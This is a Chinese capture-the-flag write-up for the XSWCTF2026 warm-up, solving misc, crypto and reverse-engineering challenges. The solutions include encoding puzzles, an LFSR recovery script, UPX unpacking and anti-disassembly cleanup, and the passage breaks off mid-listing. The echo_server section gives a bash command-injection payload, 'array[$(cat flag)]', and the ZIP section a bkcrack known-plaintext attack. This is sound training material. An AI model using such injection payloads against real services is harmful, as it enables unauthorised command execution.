# [个人团队] XSWCTF2026热身赛的Writeup（probie）

> **2026年11月07日09:00 ~ 2026年11月13日09:00**
>
> **比赛地址：http://115.231.235.113:40000/games/2/challenges**
>
> **复现地址：http://115.231.235.113:40000/games/2/challenges**

> 官方简介



# Challenges



## Misc



### echo_server

#### 题目介绍

> 连上 echo 服务，看看它是怎么处理你的输入的。

---

#### 解题过程

##### 1. 查看源码

```shell
#!/bin/bash

echo "Plaese input a number: "
read input

# TODO: 检查输入是否为合法数字，防止命令执行

if [[ "$input" -gt 10086 ]]; 
then
    echo "It's too big.";
else
    echo "It's too small.";
fi

echo "Exiting..."
exit 0
```

**分析**

- OS命令注入，类似于典型的`ping 127.0.0.1; cat /flag`，只是这个没那个无脑
- 我们这里用数组绕过，即`input = array[ls]`，通过这种方式执行和回显`shell`

##### 2. 具体攻击

```shell
nc 115.231.235.113 30572
```

```shell
array[$(cat flag)]
```

```shell
flag{8ef8b57a-1f7e-4568-8084-7845696296c6}
```

---

#### 题目答案

##### Payload

```payload
array[$(cat flag)]
```

##### Flag

```flag
flag{8ef8b57a-1f7e-4568-8084-7845696296c6}
```



### ✋😭✋

#### 题目介绍

> ✋😭✋✋😭✋怎么全是emoji，放过MISC手吧✋😭✋✋😭✋

---

#### 解题过程

##### 1. 查看题目

```shell
📧💖💊💞📧💖💉💍📧💖💉👿📧💖💉👽📧💖💊💞📧💖💉💍📧💖💉👿📧💖💉👸📧💖💊💞📧💖💉💍📧💖💉👿📧💖💉👼📧💖💊💞📧💖💉💍📧💖💉👾📧💖💉💨📧💖💊💞📧💖💉💍📧💖💉👿📧💖💉👹📧💖💊💞📧💖💉💍📧💖💉👾📧💖💉💫📧💖💊💞📧💖💉💍📧💖💉👿📧💖💉💠📧💖💊💞📧💖💉💍📧💖💉👾📧💖💉💧📧💖💊💞📧💖💉💍📧💖💉👾📧💖💉💙📧💖💊💞📧💖💉💍📧💖💉👾📧💖💉💉📧💖💊💞📧💖💉💍📧💖💉👾📧💖💉💪📧💖💊💞📧💖💉💍📧💖💉👾📧💖💉💖📧💖💊💞📧💖💉💍📧💖💉👾📧💖💉💕📧💖💊💞📧💖💉💍📧💖💉👾📧💖💉💕📧💖💊💞📧💖💉💍📧💖💉👿📧💖💉💄📧💖💊💞📧💖💉💍📧💖💉👾📧💖💉💖📧💖💊💞📧💖💉💍📧💖💉👿📧💖💉👸📧💖💊💞📧💖💉💍📧💖💉👿📧💖💉💄📧💖💊💞📧💖💉💍📧💖💉👿📧💖💉👸📧💖💊💞📧💖💉💍📧💖💉👾📧💖💉💕📧💖💊💞📧💖💉💍📧💖💉👿📧💖💉💄📧💖💊💞📧💖💉💍📧💖💉👾📧💖💉💖📧💖💊💞📧💖💉💍📧💖💉👿📧💖💈💳📧💖💊💞📧💖💉💍📧💖💉👾📧💖💉💜📧💖💊💞📧💖💉💍📧💖💉👾📧💖💉💘📧💖💊💞📧💖💉💍📧💖💉👿📧💖💉👷📧💖💊💞📧💖💉💍📧💖💉👾📧💖💉💘📧💖💊💞📧💖💉💍📧💖💉👾📧💖💉💉📧💖💊💞📧💖💉💍📧💖💉👾📧💖💉💜📧💖💊💞📧💖💉💍📧💖💉👾📧💖💉💖📧💖💊💞📧💖💉💍📧💖💉👿📧💖💈💳📧💖💊💞📧💖💉💍📧💖💉👾📧💖💉💞📧💖💊💞📧💖💉💍📧💖💉👿📧💖💉💢
```

**分析**

- Base100循环编码

```shell
https://ctf.bugku.com/tool/base100
```

```shell
XSWCTF{B4$E100_1S_S0_1N73R3$71N9}
```

---

#### 题目答案

##### Flag

```flag
XSWCTF{B4$E100_1S_S0_1N73R3$71N9}
```



### 哈基米

#### 题目介绍

> 哈基咪南北绿多，阿西噶阿西，阿西哈雅酷奶农，哈基咪哈基，哈基咪摸南北绿多，阿西噶哈雅酷奶农，哈基咪曼波亚不亚不有待有待哦吗吉利曼波，哈基咪摸南北绿多，阿西嘎哈雅酷奶农，吗吉利哇呀曼波，哈基咪哈基咪我的贝绿多，亚不亚不有待有待啊曼波啊吗吉利，哈基咪摸南北绿多，哈基咪摸南北绿多，哈基咪摸南北绿曼波

---

#### 解题过程

##### 1. 查看题目

```shell
南北绿豆哈步得龙哈奈诺娜美嘎。哦吗吉利步马美哈奈南北绿豆？椰奶龙诺吗哈里基哈基米，阿西噶压马哈砸啊菇哈基米，‍‍‍‌﻿‌‬‌哦吗吉利美砸找西哈库路曼波；阿西噶压步得窝哈步瓦南北绿豆‍‍‍﻿﻿﻿‬‬？奈诺娜美嘎没哈一达一哈步南北绿豆‍﻿﻿‌‍﻿‌﻿；‍‬‍‍‬﻿‬‍欧莫季里得龙哈步阿西噶压。‬‌‬‬‌‌‌‌哦吗吉利马美哈奈诺吗买哦吗吉利？椰奶龙买哒哒哈一找哈基米﻿﻿﻿﻿‌‍‬‬；奈诺娜美嘎龙美瓦马阿西噶压；窝那没撸多美哈一啊阿西噶压‌‌‌‌‌﻿‌‬。‌‌‌‌‌﻿‌‌奈诺娜美嘎阿哈奈美得哦吗吉利；哦吗吉利哈步啊得哈窝那没撸多？奈诺娜美嘎一啊阿美瓦阿西噶压。哈基米马美哈奶啊酷哈基米？哈基米美奶诺诺哈库路曼波，‌‌‌‌‍‬‍‌欧莫季里季窝吉美奶不喵哦吗吉利‌‌‌‌‌﻿‍﻿？欧莫季里哈菇莫绿哈库路曼波；哦吗吉利波得啊奈奈子哈基米‌‌‌‌‌﻿‬‌；欧莫季里椰哈一找阿西噶压？‌‌‌‌‌﻿‌‍库路曼波龙美瓦马美欧莫季里‌‌‌‌‌﻿‍‬。哈基米哈一啊阿哈奈美奈诺娜美嘎，哦吗吉利得哈步啊得哈阿西噶压‌‌‌‌‍‬‌﻿，‌‌‌‌‌‬﻿‍哈基米步基米哈季哒哦吗吉利‌‌‌‌‍‬‌‬；椰奶龙绿哈奶啊那哈步哦吗吉利‌‌‌‌‌﻿‌‬，哈基米一压哈一啊阿美窝那没撸多‌‌‌‌‌﻿‬‍‌‌‌‌‌﻿‌﻿，奈诺娜美嘎季美步哈美哈基米‌‌‌‌‌‬﻿‍；‌‌‌‌‌﻿‍‌库路曼波哒买哈美库路曼波？南北绿豆窝嘎美砸瓦南哈窝那没撸多。窝那没撸多波瓦噶哈菇瓦买欧莫季里‌‌‌‌‌﻿‌‌；南北绿豆哈一达一奈欧莫季里；哈基米奈子椰哈窝欧莫季里‌‌‌‌‌﻿‍﻿？库路曼波子塔美龙窝那没撸多‌‌‌‌‍‬‍‬。椰奶龙美波哈一米哦吗吉利‌‌‌‌‌‬﻿‍；南北绿豆南美砸不椰哈南北绿豆；南北绿豆砸美奶哈菇哈基米；‌‌‌‌‍‬‌‍椰奶龙莫绿美奶诺诺哦吗吉利；阿西噶压美奶美马阿西噶压。哦吗吉利哈一找龙美瓦马库路曼波‌‌‌‌‍‬‌‬？奈诺娜美嘎美哈一啊阿奈诺娜美嘎，阿西噶压哈奈美得哈步椰奶龙；窝那没撸多啊得买买阿西噶压。‌‌‌‌‍‬‍‍椰奶龙哒哒哈步哈基米，哦吗吉利得龙哈步南北绿豆。欧莫季里马美哈奈诺吗哈阿西噶压？‌‌‌‌‌﻿‌﻿欧莫季里砸米哪哈奈诺娜美嘎。椰奶龙砸啊菇哈哈基米？‌‌‌‌‌‬﻿‍欧莫季里美窝嘎哈南北绿豆，欧莫季里奶啊那哈砸阿西噶压。欧莫季里美奶美龙椰奶龙‌‌‌‌‌﻿‍‬，窝那没撸多马呀哈步得基哈阿西噶压，‌‌‌‌‌﻿‬‌窝那没撸多步哒哪哈步奈诺娜美嘎，库路曼波哒我哈砸啊菇库路曼波；窝那没撸多奈奈子库美步啊阿西噶压。库路曼波撸美瓦找撸哈步哈基米？哈基米基米哈砸美奶美哈基米。‌‌‌‌‍‬‍‬哦吗吉利奶不喵哈奶啊那奈诺娜美嘎；阿西噶压哈砸米哪哈砸啊库路曼波‌‌‌‌‍‬‌‬，阿西噶压菇哈步瓦奶哈奈诺娜美嘎；阿西噶压窝达北哈欧莫季里‌‌‌‌‍‬‌﻿‌‌‌‌‌﻿‬‍。阿西噶压窝达北哈一找米欧莫季里，阿西噶压美季美步奈南北绿豆；阿西噶压奈子季美步啊奈诺娜美嘎？奈诺娜美嘎撸美瓦找撸哈步哈基米。奈诺娜美嘎基米哈砸美奶哈欧莫季里‌‌‌‌‌﻿‌‍；阿西噶压砸美奶哈哈基米，阿西噶压一达一美龙马椰奶龙。‌‌‌‌‍‬‍‌欧莫季里呀哈步哒我哈窝窝那没撸多‌‌‌‌‌﻿‌‌？哦吗吉利达北哈一找米美奈诺娜美嘎；哦吗吉利季美步奈库路曼波，库路曼波奈子椰哈奈诺娜美嘎。南北绿豆美窝嘎美哦吗吉利，‌‌‌‌‍‬‍‌库路曼波砸瓦南哈波瓦噶阿西噶压，欧莫季里哈菇瓦买哈库路曼波？‌‌‌‌‌﻿‬‌哈基米一达一哈步哒我哈基米，南北绿豆哈砸啊菇美砸找哦吗吉利‌‌‌‌‍‬‌‬，阿西噶压西哈一米南哈步南北绿豆；哦吗吉利诺那哈步得库路曼波；哈基米龙哈步马美哈奈诺娜美嘎？椰奶龙奈诺吗奈奈哈基米，欧莫季里子季哈砸米哪欧莫季里，哈基米哈砸子哪哈奈莫窝那没撸多？奈诺娜美嘎撸美奶诺诺阿西噶压；南北绿豆美奶诺诺窝那没撸多。哦吗吉利哈步得菇哈步得窝那没撸多，哈基米龙哈步马美哈奈椰奶龙。阿西噶压诺吗买买哒哒哈基米。
```

**分析**

- 很多题目都是之前考过，或者网上有的，热身赛嘛
- 零宽隐写拿到key和原始文本

##### 2. 零宽隐写

```shell
南北绿豆哈步得龙哈奈诺娜美嘎。哦吗吉利步马美哈奈南北绿豆？椰奶龙诺吗哈里基哈基米，阿西噶压马哈砸啊菇哈基米，哦吗吉利美砸找西哈库路曼波；阿西噶压步得窝哈步瓦南北绿豆？奈诺娜美嘎没哈一达一哈步南北绿豆；欧莫季里得龙哈步阿西噶压。哦吗吉利马美哈奈诺吗买哦吗吉利？椰奶龙买哒哒哈一找哈基米；奈诺娜美嘎龙美瓦马阿西噶压；窝那没撸多美哈一啊阿西噶压。奈诺娜美嘎阿哈奈美得哦吗吉利；哦吗吉利哈步啊得哈窝那没撸多？奈诺娜美嘎一啊阿美瓦阿西噶压。哈基米马美哈奶啊酷哈基米？哈基米美奶诺诺哈库路曼波，欧莫季里季窝吉美奶不喵哦吗吉利？欧莫季里哈菇莫绿哈库路曼波；哦吗吉利波得啊奈奈子哈基米；欧莫季里椰哈一找阿西噶压？库路曼波龙美瓦马美欧莫季里。哈基米哈一啊阿哈奈美奈诺娜美嘎，哦吗吉利得哈步啊得哈阿西噶压，哈基米步基米哈季哒哦吗吉利；椰奶龙绿哈奶啊那哈步哦吗吉利，哈基米一压哈一啊阿美窝那没撸多，奈诺娜美嘎季美步哈美哈基米；库路曼波哒买哈美库路曼波？南北绿豆窝嘎美砸瓦南哈窝那没撸多。窝那没撸多波瓦噶哈菇瓦买欧莫季里；南北绿豆哈一达一奈欧莫季里；哈基米奈子椰哈窝欧莫季里？库路曼波子塔美龙窝那没撸多。椰奶龙美波哈一米哦吗吉利；南北绿豆南美砸不椰哈南北绿豆；南北绿豆砸美奶哈菇哈基米；椰奶龙莫绿美奶诺诺哦吗吉利；阿西噶压美奶美马阿西噶压。哦吗吉利哈一找龙美瓦马库路曼波？奈诺娜美嘎美哈一啊阿奈诺娜美嘎，阿西噶压哈奈美得哈步椰奶龙；窝那没撸多啊得买买阿西噶压。椰奶龙哒哒哈步哈基米，哦吗吉利得龙哈步南北绿豆。欧莫季里马美哈奈诺吗哈阿西噶压？欧莫季里砸米哪哈奈诺娜美嘎。椰奶龙砸啊菇哈哈基米？欧莫季里美窝嘎哈南北绿豆，欧莫季里奶啊那哈砸阿西噶压。欧莫季里美奶美龙椰奶龙，窝那没撸多马呀哈步得基哈阿西噶压，窝那没撸多步哒哪哈步奈诺娜美嘎，库路曼波哒我哈砸啊菇库路曼波；窝那没撸多奈奈子库美步啊阿西噶压。库路曼波撸美瓦找撸哈步哈基米？哈基米基米哈砸美奶美哈基米。哦吗吉利奶不喵哈奶啊那奈诺娜美嘎；阿西噶压哈砸米哪哈砸啊库路曼波，阿西噶压菇哈步瓦奶哈奈诺娜美嘎；阿西噶压窝达北哈欧莫季里。阿西噶压窝达北哈一找米欧莫季里，阿西噶压美季美步奈南北绿豆；阿西噶压奈子季美步啊奈诺娜美嘎？奈诺娜美嘎撸美瓦找撸哈步哈基米。奈诺娜美嘎基米哈砸美奶哈欧莫季里；阿西噶压砸美奶哈哈基米，阿西噶压一达一美龙马椰奶龙。欧莫季里呀哈步哒我哈窝窝那没撸多？哦吗吉利达北哈一找米美奈诺娜美嘎；哦吗吉利季美步奈库路曼波，库路曼波奈子椰哈奈诺娜美嘎。南北绿豆美窝嘎美哦吗吉利，库路曼波砸瓦南哈波瓦噶阿西噶压，欧莫季里哈菇瓦买哈库路曼波？哈基米一达一哈步哒我哈基米，南北绿豆哈砸啊菇美砸找哦吗吉利，阿西噶压西哈一米南哈步南北绿豆；哦吗吉利诺那哈步得库路曼波；哈基米龙哈步马美哈奈诺娜美嘎？椰奶龙奈诺吗奈奈哈基米，欧莫季里子季哈砸米哪欧莫季里，哈基米哈砸子哪哈奈莫窝那没撸多？奈诺娜美嘎撸美奶诺诺阿西噶压；南北绿豆美奶诺诺窝那没撸多。哦吗吉利哈步得菇哈步得窝那没撸多，哈基米龙哈步马美哈奈椰奶龙。阿西噶压诺吗买买哒哒哈基米。
```

```shell
哈基米方言：20d7816c-b293-407f-abe3-68fbc91d0d8b
```

##### 3. 基米解码

```shell
https://lhlnb.top/hajimi/base64
```

```shell
XSWCTF{HAh4HaH4J1jiJlj1m1MiM1Ml}
```

---

#### 题目答案

##### Flag

```flag
XSWCTF{HAh4HaH4J1jiJlj1m1MiM1Ml}
```



### 贝斯饭米粒

#### 题目介绍

> 贝斯饭米粒，集合！

---

#### 解题过程

##### 1. 分析题目

贝斯饭米粒 -> Base Family -> Base 全家桶

##### 2. Base解码

| 轮   | 编码          | 输出特征                    |
| ---- | ------------- | --------------------------- |
| 1-4  | **base85 ×4** | 69474→35570                 |
| 5    | base64        | 输出 hex 串 `524241...`     |
| 6    | hex           | 输出 b85 文本               |
| 7    | base85        | 输出 b64 文本               |
| 8    | base64        | 输出 b85 文本               |
| 9    | base85        | 输出 b32 文本               |
| 10   | base32        | 输出 b85 文本               |
| 11   | base85        | 输出 b32 文本               |
| 12   | base32        | 输出 b85 文本               |
| 13   | base85        | 输出 hex 串                 |
| 14   | hex           | 输出 b32 文本               |
| 15   | base32        | 输出 b85 文本               |
| 16   | base85        | 输出 hex 串                 |
| 17   | hex           | 输出 b85 文本               |
| 18   | base85        | 输出 b32 文本               |
| 19   | base32        | 输出 b64 文本               |
| 20   | base64        | 输出 b64 文本 `eHN3Y3Rt...` |
| 21   | **base64**    | **flag**                    |

```shell
xswctf{33eb1906-af5b-4948-92df-520d1994122a}
```

---

#### 题目答案

##### Flag

```flag
xswctf{33eb1906-af5b-4948-92df-520d1994122a}
```



### 认识一下SCNU吧

#### 题目介绍

> 华南师范大学校徽以三个“人”字交叠为主体，既呼应“以人为本”的教育宗旨，又暗含《论语》中“三人行，必有我师”的传统文化意象。

---

#### 解题过程

##### 1. LSB

扫描二维码

```shell
W0W_Y0U_f0UND_th3_PL4iNt3Xt
```

##### 2. Foremost

```shell
flag.zip
```

##### 3. 已知明文攻击

```shell
bkcrack -C flag.zip -c plaintext -p plaintext
```

```shell
[16:21:49] Keys
16dfa261 e63d4d2d 236c4c2c
```

```shell
bkcrack -C flag.zip -k 16dfa261 e63d4d2d 236c4c2c -U 123456.zip 123456
```

```shell
XSWCTF{SCNU_1S_7H3_OnLy_211_1N_Gd}
```

---

#### 题目答案

##### Flag

```flag
XSWCTF{SCNU_1S_7H3_OnLy_211_1N_Gd}
```



## Crypto



### 线性反馈移位寄存器

#### 题目介绍

> 听说这玩意儿不太安全 emmm

---

#### 解题过程

##### 1. 查看源码

```python
from secret import secret
for b in secret: assert(b == '0' or b == '1')
assert(len(secret) == 128)
# a 01 string with length 128
# your flag is flag{md5(secret).hexdigest()}

def string2bits(s):
    return [int(b) for b in s]

def bits2string(bs):
    s = [str(b) for b in bs]
    return ''.join(s)

def lfsr(state, mask):
    assert(len(state) == 128)
    assert(len(mask)  == 128)

    output = 0
    for i in range(128):
        output = output ^ (state[i] & mask[i])

    return output

if __name__ == '__main__':
    initState = [0, 1, 0, 1, 1, 0, 0, 1, 1, 0, 0, 0, 0, 1, 0, 0, 1, 0, 0, 0, 1, 1, 1, 0, 0, 1, 1, 0, 1, 1, 0, 1, 0, 0, 1, 0, 1, 0, 1, 0, 0, 1, 0, 1, 1, 0, 1, 0, 1, 1, 1, 1, 1, 1, 1, 1, 0, 1, 1, 0, 1, 0, 0, 1, 1, 0, 1, 0, 1, 0, 0, 0, 0, 0, 1, 1, 0, 1, 0, 1, 0, 0, 0, 1, 1, 1, 1, 1, 1, 1, 0, 1, 1, 0, 1, 0, 1, 0, 0, 1, 1, 1, 1, 0, 0, 1, 1, 1, 1, 0, 1, 0, 1, 1, 0, 1, 0, 0, 0, 0, 0, 0, 1, 1, 0, 1, 0, 0]
    mask = string2bits(secret)

    for i in range(256):
        state = initState[i:]
        output = lfsr(state, mask)
        initState += [output]

    outputState = bits2string(initState[128:])
    print('outputState =', outputState)
    #
    # outputState = 1010100001001011101000000100100001101011010100101011010101011010100100001110010010110111010111110000000000011011001110100011000111110100110011011011100111000000001100001000001011010011011010110110111100110101001110001001001000001110111011110001111001111111
    #
```

**分析**

- `线性反馈移位寄存器`是很多加密逻辑的基石，比如流密码，ZUC(祖冲之)
- 这道题目的漏洞点在于整个函数是 GF (2) 上的线性函数，且初始状态全公开
- 我们可以按照加密逻辑一步步解题

##### 2. 编写脚本

```python
import hashlib

I = [0,1,0,1,1,0,0,1,1,0,0,0,0,1,0,0,1,0,0,0,1,1,1,0,0,1,1,0,1,1,0,1,0,0,1,0,1,0,1,0,0,1,0,1,1,0,1,0,1,1,1,1,1,1,1,1,0,1,1,0,1,0,0,1,1,0,1,0,1,0,0,0,0,0,1,1,0,1,0,1,0,0,0,1,1,1,1,1,1,1,0,1,1,0,1,0,1,0,0,1,1,1,1,0,0,1,1,1,1,0,1,0,1,1,0,1,0,0,0,0,0,0,1,1,0,1,0,0]
O = "1010100001001011101000000100100001101011010100101011010101011010100100001110010010110111010111110000000000011011001110100011000111110100110011011011100111000000001100001000001011010011011010110110111100110101001110001001001000001110111011110001111001111111"

s = I + [int(c) for c in O]
y = [int(c) for c in O]
b, c = [0]*128, [0]*128

for i in range(256):
    r = sum((s[i+k] << k) for k in range(128))
    v = y[i]
    for j in range(128):
        if r >> j & 1:
            if b[j]:
                r ^= b[j]; v ^= c[j]
            else:
                b[j], c[j] = r, v
                break

x = [0]*128
for j in range(127, -1, -1):
    if b[j]:
        x[j] = c[j] ^ sum(x[k] for k in range(j+1, 128) if b[j] >> k & 1)

print("flag{" + hashlib.md5(''.join(map(str, x)).encode()).hexdigest() + "}")
```

```shell
flag{565abb811461dccccbb9783a14e55aef}
```

---

#### 题目答案

##### 脚本

```python
脚本如上
```

##### Flag

```flag
flag{565abb811461dccccbb9783a14e55aef}
```



## Reverse



### easyre

#### 题目介绍

> 龟缩起来，保护自己。

---

#### 解题过程

##### 1. 分析题目

根据题目介绍，猜测这道题目考的是脱壳

脱壳分两种，自动脱壳和手动脱壳

自动脱壳，一般用`upx`(原生)和`upx -d`(衍生)

手动脱壳，考法一般也有两种

手动脱壳，一种是直接看`hex`是否为UPX0，UPX1，UPX2，UPX3，UPX!等

手动脱壳，另一种流程如下

```shell
首先F9跳到UPX1段
在右上角变红的RSP处转到内存
在右下角的栈顶处写入4字节的断点
F9步过，看汇编处有E9样式的段
在E9处下断点，步到E9处
F8单步进入EOP
用Scylla先dump后IAT后Import后删除×样式的段
最后fix一下程序
```

手动脱壳可以平替自动脱壳

这道题目很明显就是自动脱壳即可

##### 2. 自动脱壳

```shell
upx -d easyre.exe
```

```shell
successfully
```

##### 3. IDA打开

###### 3.1 strings

在strings中找到一部分flag

```assembly
.data:0000000000403010 f_part2         db 'd_0n3_4nd_tw0}',0
```

###### 3.2 functions

在functions的part1中找到另一部分flag

不过需要我们转文本

```assembly
.text:0000000000401530 ; __int64 __fastcall part1()
.text:0000000000401530                 public _Z5part1v
.text:0000000000401530 _Z5part1v       proc near
.text:0000000000401530
.text:0000000000401530 var_10          = qword ptr -10h
.text:0000000000401530 var_8           = dword ptr -8
.text:0000000000401530
.text:0000000000401530                 push    rbp
.text:0000000000401531                 mov     rbp, rsp
.text:0000000000401534                 sub     rsp, 10h
.text:0000000000401538                 mov     rax, 5850557B67616C66h
.text:0000000000401542                 mov     [rbp+var_10], rax
.text:0000000000401546                 mov     [rbp+var_8], 6E345Fh
.text:000000000040154D                 add     rsp, 10h
.text:0000000000401551                 pop     rbp
.text:0000000000401552                 retn
.text:0000000000401552 _Z5part1v       endp
```

**分析**

- 注意这里有两段，一段是`0x5850557B67616C66`，另一段是`0x6E345F`

##### 4.编写脚本

```python
hex = "0x5850557B67616C66"
s = bytes.fromhex(hex.removeprefix("0x")).decode("utf-8")
print(s[::-1])
```

```shell
flag{UPX
```

```python
hex = "0x6E345F"
s = bytes.fromhex(hex.removeprefix("0x")).decode("utf-8")
print(s[::-1])
```

```shell
_4n
```

#### 题目答案

##### 脚本

```python
脚本如上
```

##### Flag

```flag
flag{UPX_4nd_0n3_4nd_tw0}
```



### ez_flower

#### 题目介绍

> 我的F5键是不是坏了？

---

#### 解题过程

##### 1. 查看汇编

```assembly
.text:00000000004018BE main            proc near               ; CODE XREF: sub_401180+242↑p
.text:00000000004018BE                                         ; DATA XREF: .pdata:000000000040606C↓o ...
.text:00000000004018BE
.text:00000000004018BE Str1            = byte ptr -100h
.text:00000000004018BE
.text:00000000004018BE                 push    rbp
.text:00000000004018BF                 sub     rsp, 120h
.text:00000000004018C6                 lea     rbp, [rsp+80h]
.text:00000000004018CE                 call    sub_401A00
.text:00000000004018D3                 lea     rcx, Buffer     ; "plz input your flag:"
.text:00000000004018DA                 call    puts
.text:00000000004018DF                 lea     rax, [rbp+0A0h+Str1]
.text:00000000004018E3                 mov     rdx, rax
.text:00000000004018E6                 lea     rcx, Format     ; "%s"
.text:00000000004018ED                 call    scanf
.text:00000000004018F2                 xor     ecx, ecx
.text:00000000004018F4                 cmp     ecx, 0
.text:00000000004018F7                 jnz     short near ptr loc_4018FB+1
.text:00000000004018F9                 jz      short near ptr loc_4018FB+1
.text:00000000004018FB
.text:00000000004018FB loc_4018FB:                             ; CODE XREF: main+39↑j
.text:00000000004018FB                                         ; main+3B↑j
.text:00000000004018FB                 call    near ptr 0FFFFFFFFA085A648h
.text:0000000000401900                 mov     rcx, rax
.text:0000000000401903                 call    sub_401550
.text:0000000000401908                 lea     rax, [rbp+0A0h+Str1]
.text:000000000040190C                 lea     rdx, Str2       ; "WFNXQ1RGe24wd195MHVfa24wd19mbDB3M3JfYzB"...
.text:0000000000401913                 mov     rcx, rax        ; Str1
.text:0000000000401916                 call    strcmp
.text:000000000040191B                 test    eax, eax
.text:000000000040191D                 jnz     short loc_40192D
.text:000000000040191F                 lea     rcx, aYouWin    ; "you win!"
.text:0000000000401926                 call    printf
.text:000000000040192B                 jmp     short loc_401939
```

**分析**

- ```assembly
  ...
  .text:00000000004018F7                 jnz     short near ptr loc_4018FB+1
  .text:00000000004018F9                 jz      short near ptr loc_4018FB+1
  ...
  .text:00000000004018FB                 call    near ptr 0FFFFFFFFA085A648h
  ...
  ```

  典型的乱跳乱call

##### 2. 解花

我们只需要把这三行先用`U`解定义，将这三地址用`D`转数据，然后将其他用`C`定义为指令，最后对整个函数用`P`重新定义函数就可以了

##### 3. 查看源码

```c
// positive sp value has been detected, the output may be wrong!
__int64 sub_4018FA()
{
  char Str1[256]; // [rsp+20h] [rbp-60h] BYREF

  ((void (__fastcall *)(char *))sub_401550)(Str1);
  if ( !strcmp(Str1, Str2) )
    printf("you win!");
  else
    printf("try again");
  return 0;
}
```

```c
char *__fastcall sub_401550(char *a1)
{
  char *result; // rax
  void *v2; // rsp
  unsigned __int64 v3; // rax
  unsigned __int64 v4; // rax
  unsigned __int64 v5; // rax
  __int64 v6; // rax
  __int64 v7; // rax
  __int64 v8; // rax
  __int64 v9; // rax
  unsigned __int64 v10; // rax
  unsigned __int64 v11; // rax
  __int64 v12; // rax
  __int64 v13; // rax
  __int64 v14; // rax
  __int64 v15; // rax
  __int64 v16; // [rsp+0h] [rbp-80h] BYREF
  unsigned int v17; // [rsp+20h] [rbp-60h] BYREF
  unsigned __int8 v18; // [rsp+27h] [rbp-59h]
  unsigned int v19; // [rsp+28h] [rbp-58h]
  unsigned __int8 v20; // [rsp+2Dh] [rbp-53h]
  unsigned __int8 v21; // [rsp+2Eh] [rbp-52h]
  unsigned __int8 v22; // [rsp+2Fh] [rbp-51h]
  char *Source; // [rsp+30h] [rbp-50h]
  __int64 v24; // [rsp+38h] [rbp-48h]
  unsigned __int64 v25; // [rsp+40h] [rbp-40h]
  __int64 v26; // [rsp+48h] [rbp-38h]
  __int64 v27; // [rsp+50h] [rbp-30h]
  int v28; // [rsp+58h] [rbp-28h]
  unsigned __int8 v29; // [rsp+5Fh] [rbp-21h]
  __int64 v30; // [rsp+60h] [rbp-20h]
  unsigned __int64 v31; // [rsp+68h] [rbp-18h]

  result = (char *)&v16;
  if ( a1 )
  {
    v27 = 256;
    v26 = 512;
    v25 = sub_402E10(a1, 256);
    if ( v25 )
    {
      v24 = v26 - 1;
      v2 = alloca(sub_402DD0());
      Source = (char *)&v17;
      v30 = 0;
      v31 = 0;
      while ( v25 > v31 + 2 )
      {
        v3 = v31++;
        v22 = a1[v3];
        v4 = v31++;
        v21 = a1[v4];
        v5 = v31++;
        v20 = a1[v5];
        v19 = (v21 << 8) | (v22 << 16) | v20;
        v6 = v30++;
        Source[v6] = off_404020[(v19 >> 18) & 0x3F];
        v7 = v30++;
        Source[v7] = off_404020[(v19 >> 12) & 0x3F];
        v8 = v30++;
        Source[v8] = off_404020[(v19 >> 6) & 0x3F];
        v9 = v30++;
        Source[v9] = off_404020[v19 & 0x3F];
      }
      if ( v31 < v25 )
      {
        v10 = v31++;
        v18 = a1[v10];
        v29 = 0;
        v28 = 0;
        if ( v31 >= v25 )
        {
          v28 = 1;
        }
        else
        {
          v11 = v31++;
          v29 = a1[v11];
        }
        v17 = (v18 << 16) | (v29 << 8);
        v12 = v30++;
        Source[v12] = off_404020[(v17 >> 18) & 0x3F];
        v13 = v30++;
        Source[v13] = off_404020[(v17 >> 12) & 0x3F];
        v14 = v30++;
        if ( v28 == 1 )
          Source[v14] = 61;
        else
          Source[v14] = off_404020[(v17 >> 6) & 0x3F];
        v15 = v30++;
        Source[v15] = 61;
      }
      Source[v30] = 0;
      strncpy(a1, Source, v27 - 1);
      result = &a1[v27 - 1];
      *result = 0;
    }
    else
    {
      *a1 = 0;
      return a1;
    }
  }
  return result;
}
```

```c
_BYTE *__fastcall sub_402E10(_BYTE *a1, unsigned __int64 a2)
{
  _BYTE *v2; // r8
  _BYTE *result; // rax

  v2 = a1;
  if ( !a2 || !*a1 )
    return 0;
  do
    result = (_BYTE *)(++a1 - v2);
  while ( a1 - v2 < a2 && *a1 );
  return result;
}
```

```c
unsigned __int64 __fastcall sub_402DD0()
{
  unsigned __int64 v0; // rax
  char *v1; // rcx
  unsigned __int64 v3; // [rsp-8h] [rbp-10h]
  char v4; // [rsp+10h] [rbp+8h] BYREF

  v3 = v0;
  v1 = &v4;
  if ( v0 >= 0x1000 )
  {
    do
    {
      v1 -= 4096;
      *(_QWORD *)v1 = *(_QWORD *)v1;
      v0 -= 4096LL;
    }
    while ( v0 > 0x1000 );
  }
  *(_QWORD *)&v1[-v0] = *(_QWORD *)&v1[-v0];
  return v3;
}
```

**分析**

- Base64

##### 4. 数据搜集

```assembly
.data:0000000000404040 Str2            db 'WFNXQ1RGe24wd195MHVfa24wd19mbDB3M3JfYzBkM30=',0
```

```assembly
.data:0000000000404020 off_404020      dq offset aAbcdefghijklmn
.data:0000000000404020                                         ; DATA XREF: sub_401550+125↑r
.data:0000000000404020                                         ; sub_401550+151↑r ...
.data:0000000000404020                                         ; "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklm"...
.data:0000000000404028                 align 20h
```

##### 5. 编写脚本

```python
import base64

enc = "WFNXQ1RGe24wd195MHVfa24wd19mbDB3M3JfYzBkM30="
print(base64.b64decode(enc).decode())
```

```shell
XSWCTF{n0w_y0u_kn0w_fl0w3r_c0d3}
```

---

#### 题目答案

##### 脚本

```python
脚本如上
```

##### Flag

```flag
XSWCTF{n0w_y0u_kn0w_fl0w3r_c0d3}
```



### fl0w3r

#### 题目介绍

> 怎么也逃不出，花花的世界

---

#### 解题过程

##### 1. 查看汇编

```assembly
.text:0000000000401270
.text:0000000000401270 _sub_648:                               ; CODE XREF: main+7B↑p
.text:0000000000401270 ; __unwind {
.text:0000000000401270                 push    rbp
.text:0000000000401271                 mov     rbp, rsp
.text:0000000000401274                 sub     rsp, 40h
.text:0000000000401278                 mov     [rbp-10h], rdi
.text:000000000040127C                 jz      near ptr loc_401288+1
.text:0000000000401282                 jnz     near ptr loc_401288+1
.text:0000000000401288
.text:0000000000401288 loc_401288:                             ; CODE XREF: .text:000000000040127C↑j
.text:0000000000401288                                         ; .text:0000000000401282↑j
.text:0000000000401288                 call    near ptr 0FFFFFFFF90D0A31Dh
.text:000000000040128D                 mov     rdi, [rbp-10h]
.text:0000000000401291                 call    _strlen
